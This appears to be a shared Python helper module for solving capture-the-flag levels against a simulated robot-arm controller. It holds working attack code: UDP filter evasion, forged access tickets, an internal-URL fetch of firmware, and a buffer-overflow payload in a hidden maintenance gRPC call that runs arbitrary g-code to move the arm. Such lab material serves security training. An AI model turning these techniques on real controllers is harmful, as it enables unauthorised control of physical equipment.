"""Общее для скриптов решения уровней L3–L7.

Участник работает своим сетевым стеком, ничего не собирается вручную. Всё, что
идёт дальше L3, уходит с одного source port: фильтр L4 помнит клиента по порту
источника, запись живёт 60 секунд. Поэтому каждый скрипт перед работой снова
прогревает порт запросом IDENTIFY на диагностике.
"""

import argparse
import gzip
import hashlib
import json
import re
import secrets
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from types import ModuleType
from typing import NamedTuple, Self

import grpc
from grpc_tools import protoc

DIAG_PORT, SESSION_PORT = 4000, 4001
ASK_BUDGET, ASK_RESEND = 12.0, 2.0
NOTE, BASE_STEP, CLAW_MIN = 64, 10.0, 50.0
FW_URL = "http://localhost:8000/archive/fw/"
HIDDEN = "controller.v1.maint.MaintenanceApi"
CORE = "core:50051"  # адрес контроллера руки в заголовке вызова dst
MD = (("dst", CORE),)
LISTEN_VISITOR, LISTEN_L7, LISTEN_L6 = 50163, 50161, 50162
CONTROLLER = "fd4d:6f76:1:2::20"  # узел 0x20 адресного блока обслуживания из карточки ячейки
SPORT = 40000
HERE = Path(__file__).resolve().parent
L6_CLIENT = HERE.parent / "public/l6/l6"
PROTO_DIR = HERE.parent / "services/l7/proto"
FLAG = re.compile(r"ctfcup\{[0-9a-f]{64}\}")


def out(label: str, text: str) -> None:
    print(f"[*] {label}: {text}", flush=True)


def is_flag(value: object) -> bool:
    """Флаг — ctfcup{<sha256>}."""
    return isinstance(value, str) and FLAG.fullmatch(value) is not None


def expect_flag(level: str, got: str | None) -> None:
    if not is_flag(got):
        raise RuntimeError(f"{level}: получено {got!r}, а не флаг ctfcup{{<sha256>}}")
    out(level, f"flag: {got}")


def family_of(host: str) -> int:
    return socket.AF_INET6 if ":" in host else socket.AF_INET


class RadioPort:
    """UDP-сокет участника с фиксированным source port — им проходит фильтр L4."""

    def __init__(self, controller: str, sport: int):
        self.host = controller.strip("[]")
        self.sock = socket.socket(family_of(self.host), socket.SOCK_DGRAM)
        self.sock.bind(("", sport))
        self.rid = 0

    def __enter__(self) -> Self:
        return self

    def __exit__(self, *_exc: object) -> None:
        self.sock.close()

    def ask(self, port: int, op: str) -> dict:
        """Запрос к контроллеру; повторы одного запроса идут с тем же rid."""
        self.rid += 1
        request = json.dumps({"rid": self.rid, "op": op, "args": {}}).encode()
        sent = 0
        deadline = time.monotonic() + ASK_BUDGET
        while True:
            self.sock.sendto(request, (self.host, port))
            sent += 1
            reply = self.answer(min(deadline, time.monotonic() + ASK_RESEND))
            if reply is not None:
                if not reply.get("ok"):
                    raise RuntimeError(f"{op} на порту {port}: отказ — {reply}")
                return reply["result"]
            if time.monotonic() >= deadline:
                break
        raise RuntimeError(
            f"{op} на порту {port} не дошёл за {sent} попыток — фильтр не пускает порт"
        )

    def answer(self, deadline: float) -> dict | None:
        """Ответ на текущий запрос или None, если до deadline его не было.

        Порт один на все инструменты: на него приходят и чужие датаграммы — кадры L6
        от прошлого клиента и запоздалые ответы. Годится только JSON с rid текущего.
        """
        while (left := deadline - time.monotonic()) > 0:
            self.sock.settimeout(left)
            try:
                data, _ = self.sock.recvfrom(65536)
            except OSError:
                return None
            try:
                reply = json.loads(data)
            except ValueError:
                continue
            if isinstance(reply, dict) and reply.get("rid") == self.rid:
                return reply
        return None


def identify(controller: str, sport: int, *, announce: bool = True) -> dict:
    """L3: IDENTIFY на UDP 4000 по IPv6 возвращает паспорт контроллера с флагом L3.

    Тот же запрос продлевает запись фильтра для порта источника (прогрев); тогда
    флаг печатать не нужно.
    """
    with RadioPort(controller, sport) as port:
        passport = port.ask(DIAG_PORT, "IDENTIFY")
    if announce:
        expect_flag("L3", passport.get("flag"))
    return passport


def hello(controller: str, sport: int) -> dict:
    """L4: прогрев порта диагностикой, затем HELLO на UDP 4001 с того же порта."""
    with RadioPort(controller, sport) as port:
        port.ask(DIAG_PORT, "IDENTIFY")
        result = port.ask(SESSION_PORT, "HELLO")
    expect_flag("L4", result.get("flag"))
    return result


def service_addr(announced: dict, given: str | None, level: str) -> str:
    """Адрес службы: названный контроллером, если участник не задал свой."""
    address = f"[{announced['addr']}]:{announced['port']}"
    if given is None:
        return address
    if given.rsplit(":", 1)[-1] != str(announced["port"]):
        raise RuntimeError(f"контроллер объявил {level} на {address}, а задано {given}")
    return f"[{given.rsplit(':', 1)[0].strip('[]')}]:{announced['port']}"


def desk_and_bridge(
    controller: str, sport: int, desk: str | None = None, bridge: str | None = None
) -> tuple[str, str]:
    """Адреса стола L5 и моста L6 так, как их объявил контроллер в HELLO."""
    upstream = {entry["svc"]: entry for entry in hello(controller, sport).get("upstream", [])}
    return service_addr(upstream["l5"], desk, "L5"), service_addr(upstream["l6"], bridge, "L6")


def staff_ticket(desk: str, sport: int) -> tuple[str, str, str]:
    """Билеты через решение L5: (сервисный, посетителя, флаг L5)."""
    from l5_forge import Desk, forge

    host, port = desk.rsplit(":", 1)
    staff, visitor, flag = forge(Desk(host.strip("[]"), int(port), sport))
    expect_flag("L5", flag)
    return staff, visitor, flag


class Tunnels:
    """Клиенты `l6 connect`; каждый процесс гасится в close()."""

    def __init__(self, bridge: str, client: Path, sport: int):
        self.bridge, self.client, self.sport = bridge, client, sport
        self.procs: dict[int, subprocess.Popen] = {}

    def open(self, port: int, ticket: str) -> grpc.Channel:
        proc = subprocess.Popen(
            [
                str(self.client),
                "connect",
                self.bridge,
                "--ticket",
                ticket,
                "--listen",
                f"127.0.0.1:{port}",
                "--sport",
                str(self.sport),
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        self.procs[port] = proc
        time.sleep(1.5)
        channel = grpc.insecure_channel(f"127.0.0.1:{port}")
        grpc.channel_ready_future(channel).result(timeout=15)
        return channel

    def close(self, port: int) -> None:
        proc = self.procs.pop(port, None)
        if proc is not None:
            proc.terminate()
            proc.wait(timeout=10)

    def close_all(self) -> None:
        for port in list(self.procs):
            self.close(port)


def tunnel(args, bridge: str, ticket: str, listen: int) -> tuple[Tunnels, grpc.Channel]:
    """Прогреть порт и открыть gRPC-адрес участника через мост L6.

    У args берутся controller, sport и l6 (клиент моста).
    """
    identify(args.controller, args.sport, announce=False)
    tunnels = Tunnels(bridge, args.l6, args.sport)
    return tunnels, tunnels.open(listen, ticket)


class Stubs(NamedTuple):
    pb: ModuleType
    cg: ModuleType
    maint_pb: ModuleType
    maint: ModuleType


def protoc_stubs(proto_dir: Path = PROTO_DIR) -> Stubs:
    """Клиентские классы gRPC из proto контроллера, включая скрытую MaintenanceApi."""
    gen = Path(tempfile.mkdtemp(prefix="player_pb_"))
    src = proto_dir / "controller/v1"
    res = protoc.main(
        [
            "protoc",
            f"--proto_path={src.parent}",
            f"--python_out={gen}",
            f"--grpc_python_out={gen}",
            str(src / "controller.proto"),
            str(src / "maintenance.proto"),
        ]
    )
    if res != 0:
        raise RuntimeError("protoc failed")
    pkg = gen / "controller"
    (pkg / "v1").mkdir(parents=True)
    for f in (gen / "v1").glob("*.py"):
        (pkg / "v1" / f.name).write_bytes(f.read_bytes())
    (pkg / "__init__.py").write_text("")
    (pkg / "v1" / "__init__.py").write_text("")
    sys.path.insert(0, str(gen))
    from controller.v1 import (
        controller_pb2,
        controller_pb2_grpc,
        maintenance_pb2,
        maintenance_pb2_grpc,
    )

    return Stubs(controller_pb2, controller_pb2_grpc, maintenance_pb2, maintenance_pb2_grpc)


def reflection_services(channel) -> list[str]:
    """L7: службы, которые контроллер называет через reflection."""
    from grpc_reflection.v1alpha import (
        reflection_pb2,
        reflection_pb2_grpc,
    )

    responses = reflection_pb2_grpc.ServerReflectionStub(channel).ServerReflectionInfo(
        iter([reflection_pb2.ServerReflectionRequest(list_services="")]),
        timeout=30,
        metadata=MD,
    )
    return [s.name for r in responses for s in r.list_services_response.service]


def pose_of(status) -> dict:
    return {
        "base": status.base_deg,
        "shoulder": status.shoulder_deg,
        "elbow": status.elbow_deg,
        "wrist": status.wrist_deg,
        "claw": status.claw_percent,
    }


def read_pose(stubs: Stubs, channel) -> dict:
    status = stubs.cg.ControllerStub(channel).GetStatus(
        stubs.pb.GetStatusRequest(), timeout=40, metadata=MD
    )
    return pose_of(status)


def core_flag_and_pose(stubs: Stubs, channel) -> tuple[str | None, dict]:
    """L6: флаг в заголовках вызова, прошедшего гейт; заодно поза руки до хода."""
    status, call = stubs.cg.ControllerStub(channel).GetStatus.with_call(
        stubs.pb.GetStatusRequest(), timeout=40, metadata=MD
    )
    return dict(call.initial_metadata()).get("x-l6-flag"), pose_of(status)


def firmware_sha(stubs: Stubs, channel) -> tuple[int, str]:
    """L7: архив прошивки через LoadJobCard; возвращает число частей и sha256 бинаря."""
    ctrl = stubs.cg.ControllerStub(channel)
    listing = ctrl.LoadJobCard(
        stubs.pb.LoadJobCardRequest(card_url=FW_URL), timeout=90, metadata=MD
    )
    parts = sorted(set(re.findall(rb"controllerd\.fw\.gz\.part-\d+", listing.raw)))
    blob = b"".join(
        ctrl.LoadJobCard(
            stubs.pb.LoadJobCardRequest(card_url=FW_URL + p.decode()), timeout=180, metadata=MD
        ).raw
        for p in parts
    )
    return len(parts), hashlib.sha256(gzip.decompress(blob)).hexdigest()


def annotate(stubs: Stubs, channel, card: bytes) -> bool:
    """L7: SetJobAnnotation с заметкой длиннее буфера — исполняет g-code из card."""
    job_id = 800000 + secrets.randbelow(99999)
    stubs.cg.ControllerStub(channel).SubmitJob(
        stubs.pb.SubmitJobRequest(job_id=job_id, gcode=b"G4 P10\n"), timeout=30, metadata=MD
    )
    payload = card.ljust(NOTE, b"\x00") + struct.pack("<Q", len(card))
    reply = stubs.maint.MaintenanceApiStub(channel).SetJobAnnotation(
        stubs.maint_pb.SetJobAnnotationRequest(job_id=job_id, note=payload),
        timeout=90,
        metadata=MD,
    )
    if not reply.ok:
        print(f"    SetJobAnnotation detail: {reply.detail!r}", flush=True)
    return reply.ok


def annotate_moved(stubs: Stubs, channel, card: bytes) -> bool | None:
    """Как annotate, но потерянный ответ RPC не считается провалом: команда могла исполниться."""
    try:
        return annotate(stubs, channel, card)
    except grpc.RpcError as e:
        print(f"    SetJobAnnotation: ответ не получен ({e.code().name}: {e.details()[:70]})")
        return None


def base_goto(deg: float) -> bytes:
    return f"G90\nG0 X{deg:.2f}\n".encode()


def base_roundtrip(stubs: Stubs, channel, before: dict) -> dict:
    """L7: переполнение — основание +10 и возврат в before; возвращает позу после возврата."""
    out("L7", f"overflow: base +{BASE_STEP:g} from {before['base']} (no M5)")
    mid = None
    try:
        annotate_moved(stubs, channel, base_goto(before["base"] + BASE_STEP))
        time.sleep(2)
        mid = read_pose(stubs, channel)
        out("L7", f"GetStatus {mid}")
    finally:
        # рука возвращается на место и тогда, когда ход или его проверка сорвались
        out("L7", f"restore base to {before['base']}")
        annotate_moved(stubs, channel, base_goto(before["base"]))
    time.sleep(2)
    after = read_pose(stubs, channel)
    out("L7", f"GetStatus {after}")
    if abs(after["base"] - before["base"]) >= 3 or after["claw"] < CLAW_MIN:
        raise RuntimeError(f"arm not restored: {after}")
    if mid is None or mid["base"] - before["base"] < BASE_STEP / 2:
        raise RuntimeError(f"base did not move: {mid}")
    if mid["claw"] < CLAW_MIN:
        raise RuntimeError(f"claw unexpectedly closed: {mid}")
    return after


def player_parser(description: str) -> argparse.ArgumentParser:
    """Общие аргументы скриптов: адрес контроллера и source port участника."""
    parser = argparse.ArgumentParser(description=description)
    parser.add_argument("--controller", default=CONTROLLER, help="адрес контроллера без порта")
    parser.add_argument("--sport", type=int, default=SPORT, help="source port участника")
    return parser
